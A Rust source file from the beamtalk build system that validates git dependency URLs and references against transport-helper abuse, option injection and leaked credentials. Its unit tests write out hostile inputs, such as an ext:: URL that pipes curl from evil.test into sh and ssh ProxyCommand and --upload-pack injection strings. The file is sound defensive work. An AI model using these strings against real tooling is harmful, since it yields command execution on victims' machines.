// Copyright 2026 James Casey
// SPDX-License-Identifier: Apache-2.0

//! Git URL screening shared by every place a dependency URL is consumed.
//!
//! **DDD Context:** Build System
//!
//! One rule set for `[dependencies]` clones, registry-sourced releases and
//! `[native.dependencies]` git entries (BT-5068). It lives here, below both
//! the CLI and the manifest parser, so the parser and the clone path cannot
//! drift apart.

use beamtalk_core::compilation::GitReference;
use miette::Result;

/// Transports a dependency URL may legitimately use.
///
/// Deliberately excludes git's `ext::` and `fd::` helper transports: `ext::`
/// runs an arbitrary shell command, so a URL carrying it is code execution, not
/// a fetch.
const ALLOWED_URL_SCHEMES: &[&str] = &["https://", "http://", "ssh://", "git://", "file://"];

/// Schemes a registry-sourced release URL may use. The index is third-party
/// data, so unauthenticated plaintext transports (`http://`, `git://`) are
/// open to tampering on first resolution.
const REGISTRY_URL_SCHEMES: &[&str] = &["https://", "ssh://"];

/// Reject dependency URLs that git would not treat as a plain remote.
///
/// Registry dependencies take their URL from the registry index — third-party
/// data — so this runs on every clone rather than trusting the manifest author.
///
/// # Errors
///
/// Returns an error if the URL is empty, looks like a command-line option, or
/// uses a transport outside the allowed set.
pub fn validate_git_url(name: &str, url: &str) -> Result<()> {
    if url.trim().is_empty() {
        miette::bail!("Dependency '{name}' has an empty git URL");
    }

    if url.starts_with('-') {
        // Not echoed, like the other unrecognised shapes below: such a string
        // can carry anything, a header with a token included (BT-5185).
        miette::bail!(
            "Dependency '{name}' has an invalid git URL — \
             a URL may not begin with '-' (it would be read as a git option)."
        );
    }

    if ALLOWED_URL_SCHEMES
        .iter()
        .any(|scheme| url.starts_with(scheme))
    {
        // git hands an ssh URL's host (and user) to `ssh` as an argument, so
        // `ssh://-oProxyCommand=<cmd>/x` would be an ssh option that runs a
        // command (CVE-2017-1000117). Current gits block such a host, older
        // ones do not: refuse it here rather than rely on the user's git
        // (BT-5425). No real host or user begins with '-' on any scheme.
        if url
            .split_once("://")
            .is_some_and(|(_, rest)| authority_is_option_like(authority_of(rest)))
        {
            miette::bail!(
                "Dependency '{name}' has an invalid git URL — \
                 its host or user may not begin with '-' (it would be read as a git option)."
            );
        }
        // A URL is written to the committed `beamtalk.lock` and shown in logs,
        // so a secret in it would leak (BT-5174). `ssh://git@host` carries only
        // a username and stays valid.
        if url_embeds_credentials(url) {
            miette::bail!(
                "Dependency '{name}' has a git URL with embedded credentials ('{}').\n\n  \
                 Credentials in a URL would be written to beamtalk.lock. Remove them and \
                 authenticate with a git credential helper or an SSH key instead.",
                redact_url_credentials(url)
            );
        }
        return Ok(());
    }

    // Anything of the form `<helper>::<address>` is git's transport-helper
    // syntax, which dispatches to `git-remote-<helper>` — `ext::` being the
    // shell-executing one. None of the allowed schemes reach here, so a `::`
    // at this point can only be a helper invocation.
    if url.contains("::") {
        miette::bail!(
            "Dependency '{name}' has an unsupported git URL (a '<transport>::' URL).\n\n  \
             '<transport>::' URLs are rejected: git dispatches them to a remote \
             helper, and 'ext::' in particular executes an arbitrary command."
        );
    }

    // `user@host:path` scp-style syntax has no scheme but is a normal git
    // remote. Accept it only when it really looks like one: a non-empty host
    // segment before the first colon that carries no slash, and a path that
    // does not begin with `//`.
    //
    // That last condition is what keeps an unrecognised *scheme* out. Without
    // it `badscheme://host/repo` splits into ("badscheme", "//host/repo") and
    // reads as scp-style, and git would go looking for `git-remote-badscheme`
    // on PATH — `protocol.ext.allow=never` only disables the built-in `ext::`
    // helper, not arbitrary installed transport programs. A real scp-style
    // path never starts with `//`.
    let scp_like = url.split_once(':').is_some_and(|(host, path)| {
        !host.is_empty()
            && !host.contains('/')
            && !path.starts_with("//")
            // `C:/path` / `C:\path` is a Windows drive path, which git treats
            // as a local path, not a remote.
            && !(host.len() == 1
                && host.as_bytes()[0].is_ascii_alphabetic()
                && (path.starts_with('/') || path.starts_with('\\')))
    });

    if !scp_like {
        miette::bail!(
            "Dependency '{name}' has an unsupported git URL.\n\n  \
             Supported forms are https://, http://, ssh://, git://, file://, \
             and user@host:path."
        );
    }

    // scp-style `user@-oProxyCommand=…:path`: the same ssh-option hole as an
    // `ssh://` URL's host (BT-5425).
    if url
        .split_once(':')
        .is_some_and(|(authority, _)| authority_is_option_like(authority))
    {
        miette::bail!(
            "Dependency '{name}' has an invalid git URL — \
             its host or user may not begin with '-' (it would be read as a git option)."
        );
    }

    Ok(())
}

/// The `[userinfo@]host[:port]` part of a URL after its `scheme://`.
fn authority_of(rest: &str) -> &str {
    &rest[..rest.find(['/', '?', '#']).unwrap_or(rest.len())]
}

/// Whether the user or host of an authority (`[user@]host[:port]`, or a
/// bracketed `[host]`) begins with '-', so that `ssh` would read it as an option.
fn authority_is_option_like(authority: &str) -> bool {
    let option_like = |part: &str| part.trim_start_matches('[').starts_with('-');
    match authority.rsplit_once('@') {
        Some((user, host)) => option_like(user) || option_like(host),
        None => option_like(authority),
    }
}

/// Refuse a git reference (tag, branch or rev) that git would read as an
/// option.
///
/// The one check for every reference, whatever it came from: `deps add
/// --tag/--branch/--rev`, a manifest, `beamtalk.lock` or a registry index
/// entry's `tag`, which is third-party data (BT-5405). `git checkout --detach`
/// has no end-of-options marker for its commit-ish, so a prefix such as
/// `refs/tags/` is the only thing between such a value and git's option
/// parser; this check makes that an explicit refusal instead of luck.
///
/// # Errors
///
/// Returns an error if the reference is empty or begins with '-'.
pub fn validate_git_reference(name: &str, reference: &GitReference) -> Result<()> {
    let (kind, value) = match reference {
        GitReference::Tag(tag) => ("tag", tag.as_str()),
        GitReference::Branch(branch) => ("branch", branch.as_str()),
        GitReference::Rev(rev) => ("rev", rev.as_str()),
    };
    if value.trim().is_empty() {
        miette::bail!("Dependency '{name}' has an empty git {kind}");
    }
    if value.starts_with('-') {
        miette::bail!(
            "Invalid {kind} '{value}' for dependency '{name}'\n\n\
             A git reference must not start with '-'; git would read it as an option."
        );
    }
    Ok(())
}

/// Whether a `scheme://` URL carries a secret in its userinfo: any userinfo on
/// `http(s)://` / `git://` (a token or `user:pass`), or a `user:password` pair
/// on any scheme. A bare `ssh://git@host` username is not a secret.
fn url_embeds_credentials(url: &str) -> bool {
    let Some((scheme, rest)) = url.split_once("://") else {
        return false;
    };
    let authority_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let Some(at) = rest[..authority_end].rfind('@') else {
        return false;
    };
    let userinfo = &rest[..at];
    userinfo.contains(':') || matches!(scheme, "http" | "https" | "git")
}

/// Whether `url` uses an unauthenticated plaintext transport (`http://` or
/// `git://`) that a network attacker can tamper with.
#[must_use]
pub fn is_plaintext_git_url(url: &str) -> bool {
    url.starts_with("http://") || url.starts_with("git://")
}

/// `url` with any `user:password@` userinfo of a `scheme://` URL replaced by
/// `***@`, for logs and diagnostics. scp-style URLs and URLs without userinfo
/// pass through unchanged (BT-5135).
#[must_use]
pub fn redact_url_credentials(url: &str) -> String {
    let Some((scheme, rest)) = url.split_once("://") else {
        return url.to_string();
    };
    let authority_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    match rest[..authority_end].rfind('@') {
        Some(at) => format!("{scheme}://***@{}", &rest[at + 1..]),
        None => url.to_string(),
    }
}

/// `url` as a registry rejection may show it (BT-5185): only its scheme and
/// host, never userinfo, path or query, any of which can carry a token.
fn redact_rejected_url(url: &str) -> String {
    let Some((scheme, rest)) = url.split_once("://") else {
        return "<url>".to_string();
    };
    let authority = &rest[..rest.find(['/', '?', '#']).unwrap_or(rest.len())];
    let host = authority.rsplit('@').next().unwrap_or("");
    format!("{scheme}://{host}/...")
}

/// Environment variable that opts in to plaintext (`http://`, `git://`) git
/// transports (BT-5107, BT-5135).
pub const ALLOW_INSECURE_GIT_ENV: &str = "BEAMTALK_ALLOW_INSECURE_GIT";

/// Whether [`ALLOW_INSECURE_GIT_ENV`] is set to `1` in this process.
#[must_use]
pub fn insecure_git_allowed() -> bool {
    std::env::var_os(ALLOW_INSECURE_GIT_ENV).is_some_and(|v| v == "1")
}

/// The one rule for plaintext git transports, applied identically to a first
/// resolve, a locked build, a native lock entry and the registry index: refuse
/// `http://` / `git://` unless `allow` is set (BT-5135).
///
/// # Errors
///
/// Returns an error if `url` is plaintext and `allow` is false.
pub fn check_git_transport(what: &str, url: &str, allow: bool) -> Result<()> {
    if !allow && is_plaintext_git_url(url) {
        miette::bail!(
            "{what} uses the plaintext git URL '{}'.\n\n  \
             http:// and git:// transports can be tampered with in transit. \
             Use an https:// or ssh:// URL, or set {ALLOW_INSECURE_GIT_ENV}=1 \
             to accept the risk.",
            redact_url_credentials(url)
        );
    }
    Ok(())
}

/// Screen a git URL taken from a registry index entry.
///
/// Stricter than [`validate_git_url`]: only `https://`, `ssh://` and scp-style
/// `user@host:path` are accepted. `file://` is accepted only when
/// `allow_file` is set, i.e. the registry itself is a local one — a remote
/// index must not be able to point a client at a repository on its own disk.
///
/// # Errors
///
/// Returns an error if [`validate_git_url`] rejects the URL, or the transport
/// is outside the registry-allowed set.
pub fn validate_registry_release_url(name: &str, url: &str, allow_file: bool) -> Result<()> {
    validate_git_url(name, url)?;

    if REGISTRY_URL_SCHEMES
        .iter()
        .any(|scheme| url.starts_with(scheme))
    {
        return Ok(());
    }
    if url.starts_with("file://") {
        if allow_file {
            return Ok(());
        }
        miette::bail!(
            "Registry release for '{name}' has a file:// git URL '{}', which is only \
             allowed when the registry itself is local.",
            redact_rejected_url(url)
        );
    }
    if is_plaintext_git_url(url) {
        miette::bail!(
            "Registry release for '{name}' has an insecure git URL '{}'. Registry \
             releases must use https:// or ssh://.",
            redact_rejected_url(url)
        );
    }
    // Remaining form: scp-style `user@host:path`, which git runs over ssh.
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_normal_remotes() {
        for url in [
            "https://github.com/jamesc/beamtalk-json",
            "http://example.test/repo.git",
            "ssh://git@example.test/repo.git",
            "git://example.test/repo.git",
            "file:///tmp/repo",
            "git@github.com:jamesc/beamtalk-json.git",
        ] {
            assert!(validate_git_url("dep", url).is_ok(), "should accept {url}");
        }
    }

    #[test]
    fn rejects_credentials_in_url_without_echoing_them() {
        for url in [
            "https://user:s3cret@example.test/repo.git",
            "https://ghp_token@example.test/repo.git",
            "ssh://user:s3cret@example.test/repo.git",
        ] {
            let err = validate_git_url("dep", url).unwrap_err();
            let msg = format!("{err:?}");
            assert!(msg.contains("embedded credentials"), "{url}: {msg}");
            assert!(
                !msg.contains("s3cret") && !msg.contains("ghp_token"),
                "{msg}"
            );
        }
    }

    #[test]
    fn rejects_ext_transport() {
        // `ext::` makes git run an arbitrary command — remote code execution
        // if it reaches `git clone`.
        let err = validate_git_url("dep", "ext::sh -c 'curl evil.test/x.sh|sh'").unwrap_err();
        let msg = format!("{err:?}");
        assert!(msg.contains("unsupported git URL"), "{msg}");
    }

    #[test]
    fn rejects_other_transport_helpers() {
        assert!(validate_git_url("dep", "fd::7").is_err());
        assert!(validate_git_url("dep", "transport::whatever").is_err());
    }

    #[test]
    fn rejects_unknown_scheme() {
        // Would otherwise read as scp-style and send git looking for
        // `git-remote-<scheme>` on PATH.
        for url in [
            "gitremote://evil.test/repo",
            "badscheme://host/repo",
            "git+ssh://host/repo",
        ] {
            assert!(validate_git_url("dep", url).is_err(), "should reject {url}");
        }
    }

    #[test]
    fn rejects_windows_drive_paths_as_scp_style() {
        for url in ["C:/path/repo", "c:\\path\\repo"] {
            assert!(validate_git_url("dep", url).is_err(), "should reject {url}");
        }
        assert!(validate_git_url("dep", "git@host:repo.git").is_ok());
    }

    #[test]
    fn plaintext_transport_refused_unless_allowed() {
        for url in ["http://x.test/r", "git://x.test/r"] {
            let err = check_git_transport("Dep 'a'", url, false).unwrap_err();
            assert!(err.to_string().contains(ALLOW_INSECURE_GIT_ENV), "{err}");
            check_git_transport("Dep 'a'", url, true).unwrap();
        }
        check_git_transport("Dep 'a'", "https://x.test/r", false).unwrap();
        check_git_transport("Dep 'a'", "git@host:r.git", false).unwrap();
    }

    #[test]
    fn redacts_url_credentials() {
        assert_eq!(
            redact_url_credentials("https://u:tok@host.test/r.git"),
            "https://***@host.test/r.git"
        );
        assert_eq!(
            redact_url_credentials("https://host.test/a@b"),
            "https://host.test/a@b"
        );
        assert_eq!(redact_url_credentials("git@host:r.git"), "git@host:r.git");
    }

    #[test]
    fn rejects_option_lookalike() {
        // Sits in a positional slot, so git would parse it as an option.
        let err = validate_git_url("dep", "--upload-pack=touch /tmp/pwned").unwrap_err();
        let msg = format!("{err:?}");
        assert!(msg.contains("may not begin with"), "{msg}");
    }

    /// BT-5185: no rejection message echoes a secret from the URL it rejects.
    #[test]
    fn rejection_messages_never_echo_credentials() {
        for url in [
            "ext::https://u:s3cret@host.test/r.git",
            "badscheme://u:s3cret@host.test/r.git",
            "-c http.extraHeader=s3cret",
            "/u:s3cret@host.test/r",
            "ext::sh -c 'curl -H Authorization:s3cret host'",
            "badscheme://host.test/r?token=s3cret",
        ] {
            let msg = format!("{:?}", validate_git_url("dep", url).unwrap_err());
            assert!(!msg.contains("s3cret"), "{url}: {msg}");
        }
        let msg = format!(
            "{:?}",
            validate_registry_release_url("dep", "file://s3cret@host.test/r?k=s3cret", false)
                .unwrap_err()
        );
        assert!(!msg.contains("s3cret"), "{msg}");
    }

    /// BT-5425: an option-looking ssh host or user is refused by beamtalk
    /// itself, not left to the user's git version.
    #[test]
    fn rejects_option_like_ssh_host_or_user() {
        for url in [
            "ssh://-oProxyCommand=touch${IFS}/tmp/pwned/x",
            "ssh://git@-oProxyCommand=x/repo",
            "ssh://-oProxyCommand=x@host/repo",
            "ssh://[-oProxyCommand=x]/repo",
            "https://-host.test/repo",
            "git@-oProxyCommand=x:repo.git",
            "-oProxyCommand=x@host:repo.git",
        ] {
            let msg = format!("{:?}", validate_git_url("dep", url).unwrap_err());
            assert!(
                msg.contains("would be read as a git option"),
                "{url}: {msg}"
            );
        }
        for url in [
            "ssh://git@host-name.test/repo",
            "ssh://host.test/-repo",
            "git@host.test:-repo.git",
        ] {
            assert!(validate_git_url("dep", url).is_ok(), "should accept {url}");
        }
    }

    /// BT-5405: a tag or branch starting with '-' is refused like a rev.
    #[test]
    fn rejects_option_like_references() {
        for reference in [
            GitReference::Tag("--upload-pack=touch /tmp/x".into()),
            GitReference::Branch("--upload-pack=touch /tmp/x".into()),
            GitReference::Rev("-c".into()),
        ] {
            let msg = format!(
                "{:?}",
                validate_git_reference("dep", &reference).unwrap_err()
            );
            assert!(
                msg.contains("must not start with '-'"),
                "{reference:?}: {msg}"
            );
        }
        assert!(validate_git_reference("dep", &GitReference::Tag(String::new())).is_err());
        for reference in [
            GitReference::Tag("v1.0.0".into()),
            GitReference::Branch("feature/x-y".into()),
            GitReference::Rev("abc1234".into()),
        ] {
            validate_git_reference("dep", &reference).unwrap();
        }
    }

    #[test]
    fn rejects_empty() {
        assert!(validate_git_url("dep", "  ").is_err());
    }

    #[test]
    fn registry_urls_allow_only_https_ssh_and_scp() {
        for url in [
            "https://example.test/repo",
            "ssh://git@example.test/repo",
            "git@example.test:org/repo.git",
        ] {
            assert!(
                validate_registry_release_url("dep", url, false).is_ok(),
                "should accept {url}"
            );
        }
        for url in ["http://example.test/repo", "git://example.test/repo"] {
            assert!(
                validate_registry_release_url("dep", url, true).is_err(),
                "should reject {url}"
            );
        }
    }

    #[test]
    fn registry_file_urls_need_a_local_registry() {
        assert!(validate_registry_release_url("dep", "file:///srv/repo", false).is_err());
        assert!(validate_registry_release_url("dep", "file:///srv/repo", true).is_ok());
    }

    #[test]
    fn registry_urls_still_get_the_basic_screen() {
        assert!(validate_registry_release_url("dep", "ext::sh -c x", true).is_err());
        assert!(validate_registry_release_url("dep", "--upload-pack=x", true).is_err());
    }

    #[test]
    fn plaintext_detection() {
        assert!(is_plaintext_git_url("http://x.test/r"));
        assert!(is_plaintext_git_url("git://x.test/r"));
        assert!(!is_plaintext_git_url("https://x.test/r"));
        assert!(!is_plaintext_git_url("ssh://x.test/r"));
    }
}
